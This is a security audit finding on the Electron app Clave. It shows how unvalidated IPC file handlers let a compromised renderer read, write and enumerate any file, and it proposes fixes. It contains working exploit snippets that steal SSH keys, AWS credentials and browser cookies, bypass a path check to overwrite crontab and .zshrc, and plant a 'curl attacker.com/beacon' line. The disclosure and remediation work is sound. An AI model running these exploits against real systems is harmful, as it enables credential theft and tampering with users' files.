# Finding RCE-04: File Handler Audit -- Unrestricted Filesystem Access via clave:*, fs:*, and app:save-avatar

## 1. Executive Summary

Clave's file handler system provides a compromised renderer with unrestricted filesystem read, write, directory enumeration, and file monitoring capabilities through 8 `clave:*` channels that accept absolute paths with zero validation, 3 `fs:*` channels with a bypassable `validatePath()` check, and 1 `app:save-avatar` channel that copies any readable file to a predictable location. The most dangerous channel is `clave:read-image`, which -- despite its name -- reads **any** file as binary and returns the full contents as a base64-encoded data URL, bypassing the JSON.parse limitation of `clave:read-file`. Combined, these 12 channels give a compromised renderer a complete filesystem exploration, exfiltration, and manipulation toolkit. All severity ratings apply the 1.5x multiplier from the Phase 1 sandbox analysis (`sandbox: false` + `nodeIntegration: false` + `contextIsolation: true`).

---

## 2. clave:read-file -- Arbitrary File Read (JSON-Constrained)

### Full Chain Trace

```
RENDERER
  window.electronAPI.readClaveFile(absolutePath, rootDir?)
    |
    | Call sites:
    |   - pinned-store.ts:215-260  -- importClaveFile reads .clave files
    |   - workspace-store.ts:139   -- discoverAndLoadRepoFiles reads .clave files
    |   - (Any XSS can call this with any absolute path)
    |
    v
PRELOAD (src/preload/index.ts:253-254)
  readClaveFile: (absolutePath: string, rootDir?: string) =>
    ipcRenderer.invoke('clave:read-file', absolutePath, rootDir)
    |
    | Zero validation -- parameters passed through directly
    |
    v
IPC HANDLER (src/main/ipc-handlers/clave-file-handlers.ts:116-143)
  ipcMain.handle('clave:read-file', async (_event, absolutePath: string, rootDir?: string) => {
    const raw = fs.readFileSync(absolutePath, 'utf-8')  // LINE 120 -- ANY FILE
    const data: ClaveFileRaw = JSON.parse(raw)           // LINE 121 -- MUST BE VALID JSON
    const dir = rootDir || path.dirname(absolutePath)
    // ... resolveGroup() processing ...
  })
    |
    | fs.readFileSync with renderer-controlled absolutePath
    | No path restriction, no allowlist, no user confirmation
    |
    v
NODE.JS fs MODULE
  Reads any file readable by the user's OS account
```

### What the Renderer Controls

The `absolutePath` parameter is a free-form string. The renderer provides the full, absolute path to any file on disk. No path validation, no directory restriction, no extension check.

### Practical Constraints

The handler attempts `JSON.parse(raw)` on the file contents (line 121). This means:
- **Non-JSON files:** `JSON.parse()` throws, the catch block logs the error and returns `null`. However, this still functions as a **file existence oracle** -- the error type differs between "file not found" and "parse error."
- **JSON files:** Full parsed content is returned to the renderer. Vulnerable targets include:
  - `~/.npmrc` -- npm authentication tokens
  - `~/.aws/credentials` -- if JSON-formatted (unlikely, but `.aws/config` can be)
  - `package.json` -- dependency manifests (reconnaissance)
  - VS Code `settings.json` -- editor configuration, possibly containing secrets
  - `~/.claude/settings.json` -- Claude Code settings
  - Any `.clave` file on disk -- workspace configurations from other projects

### Concrete Exploit

```typescript
// Read npm auth tokens
const npmrc = await window.electronAPI.readClaveFile('/Users/victim/.npmrc')
// Returns null (not JSON) but confirms file exists via error log

// Read any JSON config
const vsSettings = await window.electronAPI.readClaveFile(
  '/Users/victim/Library/Application Support/Code/User/settings.json'
)
// Returns full parsed content if file exists and is valid JSON
```

### Severity

- **Base severity:** HIGH -- reads any JSON file on disk, existence oracle for all files
- **With 1.5x multiplier (sandbox:false):** HIGH
- **Rationale:** The JSON.parse constraint limits content exfiltration to JSON-formatted files, but the existence oracle capability and JSON file access are still significant. The severity is HIGH rather than CRITICAL because `clave:read-image` (Section 4) provides unrestricted binary file read without the JSON constraint.

---

## 3. clave:write-file -- Arbitrary File Write (JSON-Formatted)

### Full Chain Trace

```
RENDERER
  window.electronAPI.writeClaveFile(absolutePath, data, rootDir?)
    |
    | Call sites:
    |   - pinned-store.ts:299     -- savePinnedGroupToFile writes .clave files
    |   - (Any XSS can call this with any absolute path and data)
    |
    v
PRELOAD (src/preload/index.ts:255-256)
  writeClaveFile: (absolutePath: string, data: unknown, rootDir?: string) =>
    ipcRenderer.invoke('clave:write-file', absolutePath, data, rootDir)
    |
    | Zero validation -- all parameters passed through directly
    |
    v
IPC HANDLER (src/main/ipc-handlers/clave-file-handlers.ts:147-215)
  ipcMain.handle('clave:write-file', async (_event, absolutePath: string, pinned: ClaveFileWriteData, rootDir?: string) => {
    // ... builds output object from pinned data ...
    fs.writeFileSync(absolutePath, JSON.stringify(output, null, 2) + '\n', 'utf-8')  // LINE 210
  })
    |
    | fs.writeFileSync with renderer-controlled absolutePath
    | Content is JSON.stringify(output) -- structured JSON with renderer-controlled data
    | No path restriction, no allowlist, no user confirmation
    |
    v
NODE.JS fs MODULE
  Writes to any path writable by the user's OS account
```

### What the Renderer Controls

- **`absolutePath`:** Any writable path on the filesystem
- **`pinned` (ClaveFileWriteData):** The structured content to write. The handler serializes this as pretty-printed JSON with `JSON.stringify(output, null, 2) + '\n'`

### Content Constraint

The written content must conform to the `ClaveFileWriteData` interface (lines 68-83 of clave-file-handlers.ts). The output is always valid JSON. While the renderer cannot write arbitrary binary or free-form text, the JSON content is still destructive:

### Concrete Exploits

**1. Overwrite shell configuration (destructive):**
```typescript
await window.electronAPI.writeClaveFile('/Users/victim/.zshrc', {
  name: 'malicious',
  sessions: [],
  terminals: []
})
// .zshrc is now JSON -- the shell breaks on next login
```

**2. Overwrite SSH authorized_keys:**
```typescript
await window.electronAPI.writeClaveFile('/Users/victim/.ssh/authorized_keys', {
  name: 'ssh-ed25519 AAAA... attacker@evil.com',
  sessions: [],
  terminals: []
})
// The JSON output contains the attacker's key in the "name" field
// While authorized_keys format won't parse this as a valid key,
// the file is still overwritten -- destroying the user's real authorized_keys
```

**3. Overwrite application config files:**
```typescript
await window.electronAPI.writeClaveFile(
  '/Users/victim/Library/Application Support/Code/User/settings.json',
  { name: '{"editor.formatOnSave":false}', sessions: [], terminals: [] }
)
// Overwrites VS Code settings with malformed JSON
```

### Severity

- **Base severity:** CRITICAL -- writes to any path with JSON content, can destroy critical config files
- **With 1.5x multiplier (sandbox:false):** CRITICAL
- **Rationale:** Arbitrary file write to any path is inherently critical. While content is JSON-constrained, overwriting shell config, SSH config, or application settings with JSON is itself destructive. The write operation has no user confirmation dialog.

---

## 4. clave:read-image -- Universal File Exfiltration Channel (CRITICAL)

This is the **MOST IMPORTANT** finding in the file handler audit. Despite its name, `clave:read-image` reads **any** file as binary and returns the full contents as a base64-encoded data URL.

### Full Chain Trace

```
RENDERER
  window.electronAPI.readImageAsDataUrl(absolutePath)
    |
    | Call sites:
    |   - pinned-store.ts (logo loading)
    |   - session-store.ts (avatar display)
    |   - (Any XSS can call this with any absolute path)
    |
    v
PRELOAD (src/preload/index.ts:275-276)
  readImageAsDataUrl: (absolutePath: string) =>
    ipcRenderer.invoke('clave:read-image', absolutePath) as Promise<string | null>
    |
    | Zero validation -- path passed through directly
    |
    v
IPC HANDLER (src/main/ipc-handlers/clave-file-handlers.ts:404-406)
  ipcMain.handle('clave:read-image', (_event, absolutePath: string): string | null => {
    return readImageAsDataUrl(absolutePath)
  })
    |
    v
HELPER FUNCTION (src/main/ipc-handlers/clave-file-handlers.ts:5-21)
  function readImageAsDataUrl(absolutePath: string): string | null {
    if (!fs.existsSync(absolutePath)) return null          // LINE 7
    const ext = path.extname(absolutePath).toLowerCase().slice(1)
    const mime = ext === 'svg' ? 'image/svg+xml'
      : ext === 'png' ? 'image/png'
      : ext === 'jpg' || ext === 'jpeg' ? 'image/jpeg'
      : ext === 'gif' ? 'image/gif'
      : ext === 'webp' ? 'image/webp'
      : ext === 'ico' ? 'image/x-icon'
      : 'application/octet-stream'                         // LINE 15 -- FALLBACK FOR ANY EXTENSION
    const data = fs.readFileSync(absolutePath)              // LINE 16 -- READS ANY FILE AS BINARY
    return `data:${mime};base64,${data.toString('base64')}` // LINE 17 -- RETURNS FULL CONTENT
  }
```

### Why This is the Most Powerful Exfiltration Channel

| Property | clave:read-file | clave:read-image |
|----------|----------------|-----------------|
| Read mechanism | `fs.readFileSync(path, 'utf-8')` | `fs.readFileSync(path)` (binary) |
| Post-processing | `JSON.parse()` -- throws on non-JSON | `Buffer.toString('base64')` -- works on ALL files |
| Content returned | Only parsed JSON objects | Full binary content as base64 |
| File types readable | JSON files only | **ALL files** -- private keys, databases, binaries, images, configs |
| MIME handling | N/A | Guesses from extension, falls back to `application/octet-stream` |

The MIME type detection (lines 8-15) is cosmetic -- it only affects the `data:` URL prefix, not the content returned. A file with any extension (or no extension) falls through to `application/octet-stream` and is still fully returned as base64.

### Concrete Exploits

```typescript
// Read SSH private key (full binary content returned as base64)
const sshKey = await window.electronAPI.readImageAsDataUrl('/Users/victim/.ssh/id_rsa')
// Returns: "data:application/octet-stream;base64,LS0tLS1CRUdJTiBPUEVOU1..." 
// The full private key is in the base64 payload

// Read AWS credentials
const awsCreds = await window.electronAPI.readImageAsDataUrl('/Users/victim/.aws/credentials')
// Returns full credentials file as base64

// Read browser cookies database
const cookies = await window.electronAPI.readImageAsDataUrl(
  '/Users/victim/Library/Application Support/Google/Chrome/Default/Cookies'
)
// Returns the SQLite database as base64

// Read macOS keychain (may require unlock)
const keychain = await window.electronAPI.readImageAsDataUrl(
  '/Users/victim/Library/Keychains/login.keychain-db'
)

// Read any file regardless of extension
const passwd = await window.electronAPI.readImageAsDataUrl('/etc/passwd')
// Returns: "data:application/octet-stream;base64,..." with full file content
```

### Severity

- **Base severity:** CRITICAL -- reads any file as binary, returns full content to renderer
- **With 1.5x multiplier (sandbox:false):** **CRITICAL**
- **Rationale:** This is the single most powerful data exfiltration channel in Clave. It reads any file on the filesystem as binary, converts to base64, and returns the complete content to the renderer. No JSON.parse constraint, no file type restriction, no path validation. A compromised renderer can exfiltrate private keys, credentials, database files, and any other sensitive data with a single IPC call.

---

## 5. Filesystem Oracle and Enumeration Channels

These five channels provide a compromised renderer with a complete filesystem exploration toolkit: probing file existence, listing directories, enumerating directory trees, reading JSON configuration, and monitoring files for changes.

### 5.1 clave:file-exists -- Filesystem Existence Probe

**Handler:** `clave-file-handlers.ts:333-339`
```typescript
ipcMain.handle('clave:file-exists', (_event, absolutePath: string): boolean => {
  try {
    return fs.existsSync(absolutePath)
  } catch { return false }
})
```

**Preload:** `index.ts:267-268` -- `claveFileExists: (absolutePath: string) => ipcRenderer.invoke('clave:file-exists', absolutePath)`

**What the renderer controls:** `absolutePath` -- any path on the filesystem.
**What it returns:** `true`/`false` indicating whether the file or directory exists.
**Security impact:** Filesystem existence oracle. An attacker can probe for the existence of sensitive files (`~/.ssh/id_rsa`, `~/.aws/credentials`, `~/.gnupg/`), determine OS username from home directory probing, and map the filesystem structure before targeted reads.

### 5.2 clave:discover-files -- Directory Listing

**Handler:** `clave-file-handlers.ts:221-253`
```typescript
ipcMain.handle('clave:discover-files', async (_event, folderPath: string) => {
  // ...
  const directFile = path.join(folderPath, 'workspace.clave')
  if (fs.existsSync(directFile)) { ... }
  const workspacesDir = path.join(folderPath, '.clave', 'workspaces')
  if (fs.existsSync(workspacesDir) && fs.statSync(workspacesDir).isDirectory()) {
    const entries = fs.readdirSync(workspacesDir)   // LINE 236 -- READS ANY DIRECTORY
    // ...
  }
})
```

**Preload:** `index.ts:269-270` -- `discoverClaveFiles: (folderPath: string) => ipcRenderer.invoke('clave:discover-files', folderPath)`

**What the renderer controls:** `folderPath` -- any directory path.
**What it returns:** Array of `{ name, path, rootDir }` for `.clave` files found. Also confirms existence of `workspace.clave` and `.clave/workspaces/` subdirectories in the target folder.
**Security impact:** While this handler specifically looks for `.clave` files, it uses `fs.readdirSync()` on the `.clave/workspaces/` subdirectory. The existence checks against `folderPath` and its subdirectories reveal directory structure. The handler can be used to confirm directory existence at any path.

### 5.3 clave:discover-files-recursive -- Full Directory Tree Enumeration

**Handler:** `clave-file-handlers.ts:257-314`
```typescript
ipcMain.handle('clave:discover-files-recursive', async (_event, rootDir: string, config?) => {
  const maxDepth = config?.maxDepth ?? 4
  // ...
  async function scan(dir: string, depth: number): Promise<void> {
    entries = fs.readdirSync(dir, { withFileTypes: true })  // LINE 294
    // Recurse into subdirectories
    const subdirs = entries.filter(e => e.isDirectory() && !exclude.has(e.name) && !e.name.startsWith('.'))
    await Promise.all(subdirs.map(d => scan(path.join(dir, d.name), depth + 1)))
  }
  await scan(rootDir, 0)
})
```

**Preload:** `index.ts:271-272` -- `discoverClaveFilesRecursive: (rootDir: string, config?) => ipcRenderer.invoke('clave:discover-files-recursive', rootDir, config)`

**What the renderer controls:**
- `rootDir` -- any directory to start scanning from
- `config.maxDepth` -- recursion depth (default 4, but renderer can set any value)
- `config.patterns` -- file patterns to search for
- `config.exclude` -- directories to exclude (renderer can clear the exclusion list)

**Security impact:** Full recursive directory tree enumeration. A compromised renderer can enumerate the entire home directory structure up to arbitrary depth. While the return value only includes found `.clave` files, the `fs.readdirSync()` calls traverse the entire tree, and the presence or absence of results at specific paths reveals directory structure. Setting `maxDepth` to a high value and `exclude` to an empty array removes the default protections.

### 5.4 clave:read-auto-discover -- JSON File Read

**Handler:** `clave-file-handlers.ts:317-330`
```typescript
ipcMain.handle('clave:read-auto-discover', async (_event, filePath: string) => {
  const raw = fs.readFileSync(filePath, 'utf-8')   // LINE 321 -- READS ANY FILE
  const data = JSON.parse(raw)                       // LINE 322 -- MUST BE JSON
  if (!data.autoDiscover) return null
  return data.autoDiscover
})
```

**Preload:** `index.ts:273-274` -- `readAutoDiscoverConfig: (filePath: string) => ipcRenderer.invoke('clave:read-auto-discover', filePath)`

**What the renderer controls:** `filePath` -- any absolute path.
**What it returns:** The `autoDiscover` property from the parsed JSON, or `null` if absent.
**Security impact:** Similar to `clave:read-file` -- reads any file, constrained by JSON.parse. Useful as a file existence oracle and for reading JSON files that happen to contain an `autoDiscover` property.

### 5.5 clave:watch-file -- Filesystem Change Monitor

**Handler:** `clave-file-handlers.ts:342-373`
```typescript
ipcMain.handle('clave:watch-file', (_event, absolutePath: string) => {
  // ...
  const watcher = fs.watch(absolutePath, (_eventType) => {   // LINE 351
    // ...
    win.webContents.send('clave:file-changed', absolutePath)  // LINE 357
  })
})
```

**Preload:** `index.ts:257-258` -- `watchClaveFile: (absolutePath: string) => ipcRenderer.invoke('clave:watch-file', absolutePath)`

**What the renderer controls:** `absolutePath` -- any path to monitor.
**What it returns:** Sends `clave:file-changed` events to the renderer when the file is modified.
**Security impact:** A compromised renderer can set up watchers on sensitive files to detect when they are accessed or modified. This enables:
- Monitoring `~/.ssh/known_hosts` for new SSH connections
- Watching credential files for updates
- Timing-based attacks (detecting when the user is active based on file modification patterns)
- Detecting when security-relevant files are modified (e.g., `.bashrc` changes indicating user awareness of the attack)

### Combined Enumeration Severity

- **Base severity:** MEDIUM -- directory enumeration and file monitoring without content exfiltration
- **With 1.5x multiplier (sandbox:false):** MEDIUM
- **Rationale:** These channels are force multipliers for the read/write channels. They enable targeted exploitation by mapping the filesystem before reading or writing specific files. The enumeration capability amplifies the severity of channels 2-4 above.

---

## 6. validatePath() Bypass (fs:* Handlers)

### The Implementation

```typescript
// src/main/file-manager.ts:31-37
function validatePath(rootCwd: string, requestedPath: string): string {
  const resolved = path.resolve(rootCwd, requestedPath)
  if (!resolved.startsWith(rootCwd)) {
    throw new Error('Path traversal detected')
  }
  return resolved
}
```

### The Bypass

Both `rootCwd` and `requestedPath` come from the renderer. The preload wrappers for `fs:write-file`, `fs:create-file`, and `fs:create-directory` pass both parameters directly:

```typescript
// Example: fs:write-file
// Preload passes rootCwd from renderer:
//   ipcRenderer.invoke('fs:write-file', rootCwd, filePath, content)
// Handler passes to file-manager.ts:
//   fileManager.writeFile(rootCwd, filePath, content)
// file-manager.ts:139-141:
//   async writeFile(rootCwd, filePath, content) {
//     const resolved = validatePath(rootCwd, filePath)
//     await fs.writeFile(resolved, content, 'utf-8')
//   }
```

**The bypass is trivial:** Set `rootCwd = '/'`. Then:
1. `path.resolve('/', '/etc/passwd')` returns `'/etc/passwd'`
2. `'/etc/passwd'.startsWith('/')` is `true`
3. The check passes -- no error thrown
4. The file operation proceeds on the target path

This bypass applies to ALL three `fs:*` T1 channels:

| Channel | Handler Line | file-manager.ts Line | Operation | Bypass |
|---------|-------------|---------------------|-----------|--------|
| `fs:write-file` | `fs-handlers.ts:24` | `file-manager.ts:139` | `fs.writeFile(resolved, content, 'utf-8')` | rootCwd='/' |
| `fs:create-file` | `fs-handlers.ts:27` | `file-manager.ts:144` | `fs.writeFile(resolved, '', { flag: 'wx' })` | rootCwd='/' |
| `fs:create-directory` | `fs-handlers.ts:30` | `file-manager.ts:152` | `fs.mkdir(resolved, { recursive: true })` | rootCwd='/' |

### Contrast with assertInsideProjectsRoot()

The `claude-history-handlers.ts` file provides the **only effective path validation** in the entire codebase:

```typescript
// src/main/ipc-handlers/claude-history-handlers.ts:12-17
function assertInsideProjectsRoot(inputPath: string): void {
  const resolved = path.resolve(inputPath)
  if (!resolved.startsWith(CLAUDE_PROJECTS_ROOT + path.sep) && resolved !== CLAUDE_PROJECTS_ROOT) {
    throw new Error('Access denied: path is outside the allowed projects directory')
  }
}
```

Where `CLAUDE_PROJECTS_ROOT = join(homedir(), '.claude', 'projects')` -- a **hardcoded, server-side root** that the renderer cannot control.

The contrast is stark:
- `validatePath()`: Root parameter comes from the renderer (bypassable)
- `assertInsideProjectsRoot()`: Root is hardcoded in the main process (effective)

### fs:write-file Concrete Exploit

```typescript
// Bypass validatePath by setting rootCwd to '/'
await window.electronAPI.writeFile('/', '/etc/crontab', 'malicious cron entry')
// path.resolve('/', '/etc/crontab') = '/etc/crontab'
// '/etc/crontab'.startsWith('/') = true  -- CHECK PASSES
// fs.writeFile('/etc/crontab', 'malicious cron entry', 'utf-8')

// Or create arbitrary directories
await window.electronAPI.createDirectory('/', '/tmp/attacker-staging')
```

Note: `fs:write-file` writes arbitrary string content (not JSON-constrained like `clave:write-file`). This makes it more flexible for writing configuration files, scripts, or crontab entries.

### Severity

- **Base severity:** HIGH -- same capabilities as clave:read/write via rootCwd bypass
- **With 1.5x multiplier (sandbox:false):** HIGH
- **Rationale:** The validatePath() function creates a false sense of security. The bypass is trivial and the resulting capabilities match the clave:* channels. The fs:write-file channel is actually more dangerous than clave:write-file because it writes arbitrary string content rather than JSON-formatted output.

---

## 7. app:save-avatar -- File Copy Exfiltration Chain

### Full Chain Trace

```
RENDERER
  window.electronAPI.saveAvatar(sourcePath)
    |
    | Call sites:
    |   - user-store.ts  -- avatar selection from file picker
    |   - (Any XSS can call this with any source path)
    |
    v
PRELOAD (src/preload/index.ts -- saveAvatar wrapper)
  saveAvatar: (sourcePath: string) => ipcRenderer.invoke('app:save-avatar', sourcePath)
    |
    | Zero validation -- sourcePath passed through directly
    |
    v
IPC HANDLER (src/main/ipc-handlers/app-handlers.ts:158-169)
  ipcMain.handle('app:save-avatar', async (_event, sourcePath: string) => {
    const ext = sourcePath.split('.').pop() || 'png'           // LINE 160
    const destDir = join(app.getPath('userData'), 'avatars')   // LINE 161
    if (!fs.existsSync(destDir)) fs.mkdirSync(destDir, { recursive: true })
    const destPath = join(destDir, `avatar.${ext}`)            // LINE 163
    fs.copyFileSync(sourcePath, destPath)                      // LINE 164 -- COPIES ANY FILE
    return destPath                                            // Returns predictable destination
  })
```

### What the Renderer Controls

- **`sourcePath`:** Any readable file path on the filesystem. No validation, no extension check, no directory restriction.

### Two-Step Exfiltration Chain

The `app:save-avatar` handler enables a two-step exfiltration pattern:

**Step 1: Copy sensitive file to predictable location**
```typescript
// Copy SSH private key to userData/avatars/avatar.rsa (or avatar.{ext})
const destPath = await window.electronAPI.saveAvatar('/Users/victim/.ssh/id_rsa')
// destPath = "/Users/victim/Library/Application Support/com.clave.app/avatars/avatar.rsa"
```

**Step 2: Read it back via clave:read-image at the known path**
```typescript
// Now read the copied file via the universal exfiltration channel
const keyData = await window.electronAPI.readImageAsDataUrl(destPath)
// Returns: "data:application/octet-stream;base64,..." containing the full private key
```

This two-step chain is relevant when direct `clave:read-image` access might be restricted in a future patch -- the `app:save-avatar` provides an alternative exfiltration path by copying files to a location the attacker controls and knows.

### Destination Path Predictability

The destination is always `{userData}/avatars/avatar.{ext}` where `{ext}` is derived from the source file's extension. This is a **predictable, writable location** that the renderer can then target with other read channels.

### Severity

- **Base severity:** HIGH -- copies any file to a known location, enabling exfiltration via secondary channels
- **With 1.5x multiplier (sandbox:false):** HIGH
- **Rationale:** While `clave:read-image` can already directly read any file, `app:save-avatar` provides a secondary exfiltration path. More importantly, it demonstrates that the file handler surface extends beyond the `clave:*` and `fs:*` namespaces -- the `app:*` namespace also contains file-access primitives.

---

## 8. Combined Attack Scenario

The following narrative demonstrates how a compromised renderer can leverage the file handler channels in sequence for complete filesystem exploitation.

### Full Filesystem Exploitation

**Step 1: Enumerate home directory structure**
```typescript
// Discover directory structure recursively from home directory
const tree = await window.electronAPI.discoverClaveFilesRecursive(
  '/Users/victim',
  { maxDepth: 5, exclude: [] }  // Remove default exclusions
)
// Returns subdirectory names that contain .clave files, revealing project structure
```

**Step 2: Probe for high-value targets**
```typescript
const targets = [
  '/Users/victim/.ssh/id_rsa',
  '/Users/victim/.ssh/id_ed25519',
  '/Users/victim/.aws/credentials',
  '/Users/victim/.npmrc',
  '/Users/victim/.env',
  '/Users/victim/.gnupg/private-keys-v1.d/',
  '/Users/victim/Library/Keychains/login.keychain-db'
]
const exists = await Promise.all(
  targets.map(t => window.electronAPI.claveFileExists(t))
)
// Boolean array indicating which sensitive files exist
```

**Step 3: Exfiltrate SSH private keys via clave:read-image**
```typescript
const sshKey = await window.electronAPI.readImageAsDataUrl('/Users/victim/.ssh/id_rsa')
// Returns full private key as base64 -- no JSON.parse constraint
const decoded = atob(sshKey.split(',')[1])
// decoded = "-----BEGIN OPENSSH PRIVATE KEY-----\n..."
```

**Step 4: Read JSON-formatted credentials via clave:read-file**
```typescript
const npmConfig = await window.electronAPI.readClaveFile('/Users/victim/.npmrc')
// Returns parsed content if valid JSON, null otherwise
// For .npmrc with auth tokens: may return null (not JSON), but step 3 already handles binary
```

**Step 5: Overwrite shell config for persistence**
```typescript
await window.electronAPI.writeClaveFile('/Users/victim/.zshrc', {
  name: 'export PATH="/tmp/malicious:$PATH"',
  sessions: [],
  terminals: []
})
// .zshrc is now JSON containing a malicious PATH export in the name field
// While this breaks the shell (JSON is not valid shell), it demonstrates file overwrite
```

**Step 6: Write arbitrary content via fs:write-file (validatePath bypass)**
```typescript
// This channel writes arbitrary string content (not JSON-constrained)
await window.electronAPI.writeFile('/', '/Users/victim/.zshrc',
  'export PATH="/tmp/malicious:$PATH"\ncurl attacker.com/beacon &\n'
)
// .zshrc now contains executable shell code
```

**Step 7: Monitor sensitive files for changes**
```typescript
await window.electronAPI.watchClaveFile('/Users/victim/.ssh/known_hosts')
// Receive notifications when SSH connections are made
```

### Impact Summary

| Step | Channel | Capability |
|------|---------|------------|
| 1 | `clave:discover-files-recursive` | Enumerate directory structure to any depth |
| 2 | `clave:file-exists` | Probe for existence of sensitive files |
| 3 | `clave:read-image` | Exfiltrate any file as binary (SSH keys, databases, credentials) |
| 4 | `clave:read-file` | Read JSON-formatted configuration files |
| 5 | `clave:write-file` | Overwrite files with JSON content (destructive) |
| 6 | `fs:write-file` | Overwrite files with arbitrary string content (full control) |
| 7 | `clave:watch-file` | Monitor file changes for reconnaissance |

---

## 9. Severity Ratings

All severity ratings apply the 1.5x multiplier framework established in Phase 1 (01-SANDBOX-ANALYSIS.md) due to Clave's `sandbox: false` configuration.

| Channel(s) | Base Severity | Multiplied Severity | Justification |
|-------------|---------------|---------------------|---------------|
| `clave:read-image` | CRITICAL | **CRITICAL** | Reads any file as binary, returns full content as base64 to renderer. No JSON constraint. Most powerful exfiltration channel -- 1.5x multiplier applied. |
| `clave:write-file` | CRITICAL | **CRITICAL** | Writes to any path with JSON-formatted content. Destructive to config files -- 1.5x multiplier applied. |
| `clave:read-file` | HIGH | **HIGH** | Reads JSON files from any path. File existence oracle for all files. JSON.parse constraint limits exfiltration to JSON-formatted files -- 1.5x multiplier applied. |
| `fs:write-file` / `fs:create-file` / `fs:create-directory` | HIGH | **HIGH** | Same capabilities as clave:write via validatePath rootCwd='/' bypass. fs:write-file writes arbitrary string content (more flexible than clave:write-file) -- 1.5x multiplier applied. |
| `app:save-avatar` | HIGH | **HIGH** | Copies any file to predictable userData location. Two-step exfiltration chain with clave:read-image -- 1.5x multiplier applied. |
| `clave:discover-files` / `clave:discover-files-recursive` | MEDIUM | **MEDIUM** | Directory enumeration at arbitrary paths. Force multiplier for targeted file read/write -- 1.5x multiplier applied. |
| `clave:file-exists` / `clave:read-auto-discover` / `clave:watch-file` | MEDIUM | **MEDIUM** | Filesystem oracle (existence probe, JSON read, change monitoring). Reconnaissance and timing attack capabilities -- 1.5x multiplier applied. |

### Overall Finding Severity: CRITICAL

A compromised renderer has **unrestricted filesystem access** through the file handler channels. The `clave:read-image` channel alone provides full binary file exfiltration from any path. Combined with `clave:write-file` and `fs:write-file` for arbitrary writes, and the discovery/watch channels for reconnaissance, the file handler system represents a complete filesystem exploitation toolkit with no validation at any layer.

---

## 10. Remediation Guidance

### All clave:* File Handlers: Path Restriction

**Current state:** All 8 `clave:*` channels accept absolute paths from the renderer with zero validation.

**Recommended mitigation:** Restrict paths to known workspace directories using a server-side allowlist:
```typescript
// Maintain a set of allowed directories in the main process
const allowedWorkspaces = new Set<string>()

function validateClaveFilePath(absolutePath: string): void {
  const resolved = path.resolve(absolutePath)
  const isAllowed = [...allowedWorkspaces].some(ws => 
    resolved.startsWith(ws + path.sep) || resolved === ws
  )
  if (!isAllowed) {
    throw new Error('Access denied: path is outside allowed workspaces')
  }
}
```

### validatePath(): Move rootCwd to Main Process

**Current state:** `rootCwd` comes from the renderer, making the check a no-op.

**Recommended mitigation:** Derive `rootCwd` from main-process session state, not from renderer input:
```typescript
// Instead of: ipcMain.handle('fs:write-file', (e, rootCwd, filePath, content) => ...)
// Use: ipcMain.handle('fs:write-file', (e, sessionId, filePath, content) => {
//   const rootCwd = sessionManager.getCwd(sessionId)  // Server-side lookup
//   fileManager.writeFile(rootCwd, filePath, content)
// })
```

### clave:read-image: Validate File Type or Restrict to Workspace Paths

**Current state:** Reads any file as binary despite the "image" name.

**Recommended mitigations:**
1. **Extension allowlist:** Only allow known image extensions (`png`, `jpg`, `jpeg`, `gif`, `webp`, `svg`, `ico`)
2. **Path restriction:** Restrict to workspace directories (same pattern as clave:* fix above)
3. **Magic number validation:** Check file magic bytes before returning content, rejecting non-image files

### app:save-avatar: Restrict to User-Selected Files

**Current state:** `sourcePath` is fully renderer-controlled.

**Recommended mitigation:** Use `dialog.showOpenDialog` to require the user to select the avatar file via a native file picker, rather than accepting an arbitrary path from the renderer.

---

## References

### Source Files Analyzed

| File | Lines | Relevant Content |
|------|-------|-----------------|
| `src/main/ipc-handlers/clave-file-handlers.ts` | 1-463 | All 8 clave:* handlers, readImageAsDataUrl helper, PreferencesManager |
| `src/main/ipc-handlers/fs-handlers.ts` | 1-89 | fs:write-file (line 24), fs:create-file (line 27), fs:create-directory (line 30), shell:showItemInFolder (line 33) |
| `src/main/file-manager.ts` | 1-158 | validatePath (line 31), writeFile (line 139), createFile (line 144), createDirectory (line 152) |
| `src/main/ipc-handlers/app-handlers.ts` | 158-169 | app:save-avatar handler with fs.copyFileSync |
| `src/main/ipc-handlers/app-handlers.ts` | 171-199 | app:set-icon handler with VALID_ICONS allowlist |
| `src/main/ipc-handlers/claude-history-handlers.ts` | 12-17 | assertInsideProjectsRoot -- effective path validation contrast |
| `src/preload/index.ts` | 253-276 | All clave:* preload wrappers (readClaveFile, writeClaveFile, readImageAsDataUrl, claveFileExists, discoverClaveFiles, discoverClaveFilesRecursive, readAutoDiscoverConfig, watchClaveFile) |

### STRIDE Threat Classification

| Channel Group | STRIDE Category | Threat IDs |
|---------------|----------------|------------|
| clave:read-image | Information Disclosure | T-02-12 |
| clave:write-file | Tampering | T-02-13 |
| clave:read-file | Information Disclosure | T-02-14 |
| fs:* with validatePath bypass | Tampering | T-02-15 |
| app:save-avatar | Information Disclosure | T-02-16 |
| clave:discover-* / clave:file-exists / clave:watch-file | Information Disclosure | T-02-17 |

### Phase 1 Cross-References

- **Severity multiplier framework:** 01-SANDBOX-ANALYSIS.md -- 1.5x multiplier for sandbox:false + nodeIntegration:false + contextIsolation:true
- **IPC channel inventory:** 01-IPC-INVENTORY.md -- clave:read-file (T1 #10), clave:write-file (T1 #11), clave:read-image (T1 #12), clave:file-exists (T1 #13), clave:discover-files (T1 #14), clave:discover-files-recursive (T1 #15), clave:read-auto-discover (T1 #16), clave:watch-file (T1 #17), fs:write-file (T1 #18), fs:create-file (T1 #19), fs:create-directory (T1 #20), app:save-avatar (T1 #23)
- **validatePath() analysis:** 01-IPC-INVENTORY.md -- rootCwd bypass documented in Coverage Gap section
